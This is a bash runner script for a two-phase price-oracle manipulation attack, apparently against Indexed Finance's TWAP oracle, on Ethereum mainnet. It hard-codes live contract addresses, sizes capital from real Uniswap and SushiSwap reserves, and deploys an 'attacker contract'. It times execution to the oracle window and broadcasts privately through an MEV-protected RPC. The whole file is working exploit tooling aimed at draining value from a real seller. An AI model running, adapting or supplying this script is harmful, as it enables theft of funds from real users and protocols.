#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

usage() {
  cat >&2 <<'EOF'
Usage: ./run.sh <prepare|execute> [--broadcast]
  Dry-run is the default: runs forge script simulation only (SIMULATE_ONLY=1).
  To broadcast you must pass --broadcast AND export CONFIRM_BROADCAST=YES.
Environment required (names only): PRIVATE_KEY, RPC_URL.
  prepare: optional WUNI_WEI (default 11000000000000000 = 0.011 WETH), MAX_TOTAL_WEI (default 1 ether)
  execute: ATTACKER_CONTRACT (printed by prepare), optional AMOUNT_OUT_RGT
Recommended RPC_URL for broadcast: REDACTED (or https://rpc.mevblocker.io)
EOF
  exit 2
}

PHASE="${1:-}"; shift || true
[[ "$PHASE" == "prepare" || "$PHASE" == "execute" ]] || usage
BROADCAST=false
for arg in "$@"; do
  case "$arg" in
    --broadcast) BROADCAST=true ;;
    *) echo "Unknown argument: $arg" >&2; usage ;;
  esac
done

: "${PRIVATE_KEY:?PRIVATE_KEY is required (never written to files)}"
: "${RPC_URL:?RPC_URL is required (use env name, never commit URL/key)}"

RUNE="0x3155BA85D5F96b2d030a4966AF206230e46849cb"
RGT="0xD291E7a03283640FDc51b121aC401383A46cC623"
WETH="0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"
FACTORY="0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f"
ORACLE="0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A"
SELLER="0xBe54f877a0B4B85c01456af1ec95426C70925334"
SUSHI_RGT_PAIR="0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04"

echo "== Chain check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
echo "chain id: $CHAIN_ID"
[[ "$CHAIN_ID" == "1" ]] || { echo "ABORT: expected chain id 1"; exit 1; }
ATK="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "owner/attacker: $ATK"
BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
BLOCK_TS="$(cast block latest --rpc-url "$RPC_URL" | awk '/^timestamp/{print $2; exit}')"
echo "block: $BLOCK timestamp: $BLOCK_TS"

SELLER_BAL="$(cast call "$RUNE" 'balanceOf(address)(uint256)' "$SELLER" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "seller RUNE balance wei: $SELLER_BAL"
[[ "$SELLER_BAL" != "0" ]] || { echo "ABORT: seller has no RUNE"; exit 1; }

if [[ "$PHASE" == "prepare" ]]; then
  WUNI="${WUNI_WEI:-11000000000000000}"
  MAX_TOTAL="${MAX_TOTAL_WEI:-1000000000000000000}"
  echo "== Oracle / liquidity preflight"
  CU_RUNE="$(cast call "$ORACLE" 'canUpdatePrice(address)(bool)' "$RUNE" --rpc-url "$RPC_URL")"
  CU_RGT="$(cast call "$ORACLE" 'canUpdatePrice(address)(bool)' "$RGT" --rpc-url "$RPC_URL")"
  echo "canUpdatePrice RUNE: $CU_RUNE  RGT: $CU_RGT"
  [[ "$CU_RUNE" == "true" && "$CU_RGT" == "true" ]] || { echo "ABORT: oracle cannot write observation now (wait for sufficient delay / next hour window)"; exit 1; }
  UNI_PAIR="$(cast call "$FACTORY" 'getPair(address,address)(address)' "$RGT" "$WETH" --rpc-url "$RPC_URL")"
  echo "UNI RGT/WETH pair: $UNI_PAIR"
  [[ "$UNI_PAIR" != "0x0000000000000000000000000000000000000000" ]] || { echo "ABORT: no UNI pair"; exit 1; }
  echo "UNI reserves:   $(cast call "$UNI_PAIR" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | tr '\n' ' ')"
  echo "SUSHI reserves: $(cast call "$SUSHI_RGT_PAIR" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | tr '\n' ' ')"
  read -r WSUSHI TOTAL <<<"$(python3 - "$UNI_PAIR" "$SUSHI_RGT_PAIR" "$WETH" "$WUNI" "$RPC_URL" <<'PY'
import sys, subprocess
uni_pair, sushi_pair, weth, wuni, rpc = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4]), sys.argv[5]
def reserve_eth(pair):
    t0 = subprocess.check_output(["cast","call",pair,"token0()(address)","--rpc-url",rpc], text=True).strip().split()[0].lower()
    rs_out = subprocess.check_output(["cast","call",pair,"getReserves()(uint112,uint112,uint32)","--rpc-url",rpc], text=True)
    rs = [int(line.split()[0]) for line in rs_out.strip().splitlines() if line.strip()]
    r0, r1 = rs[0], rs[1]
    return r0 if t0 == weth.lower() else r1
uni_w = reserve_eth(uni_pair); sushi_w = reserve_eth(sushi_pair)
wsushi = wuni * sushi_w // uni_w
total = wuni + wsushi + 10**12
print(wsushi, total)
PY
)"
  echo "wUni wei: $WUNI  wSushi wei: $WSUSHI  total wei: $TOTAL"
  python3 - "$TOTAL" "$MAX_TOTAL" <<'PY'
import sys
total, mx = map(int, sys.argv[1:])
if total > mx:
    print(f"ABORT: total {total} > MAX_TOTAL_WEI {mx}"); raise SystemExit(1)
PY
  ATK_BAL="$(cast balance "$ATK" --rpc-url "$RPC_URL")"
  GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
  echo "attacker ETH wei: $ATK_BAL  gas price wei: $GAS_PRICE"
  if [[ "$BROADCAST" == "true" ]]; then
    python3 - "$ATK_BAL" "$TOTAL" "$GAS_PRICE" <<'PY'
import sys
bal, total, gp = map(int, sys.argv[1:])
if bal < total + gp * 6_000_000:
    print("ABORT: attacker ETH balance insufficient for capital + prepare gas"); raise SystemExit(1)
PY
    echo "capital/gas preflight: OK"
  else
    echo "dry-run: sender funded locally by SIMULATE_ONLY; no on-chain balance required"
  fi
else
  : "${ATTACKER_CONTRACT:?ATTACKER_CONTRACT is required for execute}"
  CODE="$(cast code "$ATTACKER_CONTRACT" --rpc-url "$RPC_URL")"
  [[ "$CODE" != "0x" ]] || { echo "ABORT: ATTACKER_CONTRACT has no code"; exit 1; }
  PREPARED_AT="$(cast call "$ATTACKER_CONTRACT" 'preparedAt()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  EXECUTED="$(cast call "$ATTACKER_CONTRACT" 'executed()(bool)' --rpc-url "$RPC_URL")"
  echo "ATTACKER_CONTRACT: $ATTACKER_CONTRACT preparedAt: $PREPARED_AT executed: $EXECUTED"
  [[ "$EXECUTED" == "false" ]] || { echo "ABORT: already executed"; exit 1; }
  python3 - "$BLOCK_TS" "$PREPARED_AT" <<'PY'
import sys
now, t0 = map(int, sys.argv[1:])
el = now - t0
print(f"TWAP elapsed: {el}s (min 1200, max 172800)")
if el < 1200:
    print(f"ABORT: TWAP_NOT_MATURE; wait {1200-el}s more (about {(1200-el+59)//60} min)"); raise SystemExit(1)
if el > 172800:
    print("ABORT: TWAP_EXPIRED (>2 days); use recover() and restart"); raise SystemExit(1)
PY
  echo "TWAP timing preflight: OK"
fi

if [[ "$BROADCAST" == "true" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: export CONFIRM_BROADCAST=YES to broadcast"; exit 1; }
  echo "== BROADCAST $PHASE: submitting privately through RPC_URL=$RPC_URL (key read from env, not printed)"
  env PHASE="$PHASE" forge script script/IndexedFinanceTwap.s.sol:IndexedFinanceTwapScript \
    --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "== DRY-RUN $PHASE (no broadcast): local simulation only"
  env PHASE="$PHASE" SIMULATE_ONLY=1 forge script script/IndexedFinanceTwap.s.sol:IndexedFinanceTwapScript \
    --rpc-url "$RPC_URL" --skip-simulation -vvvv
fi
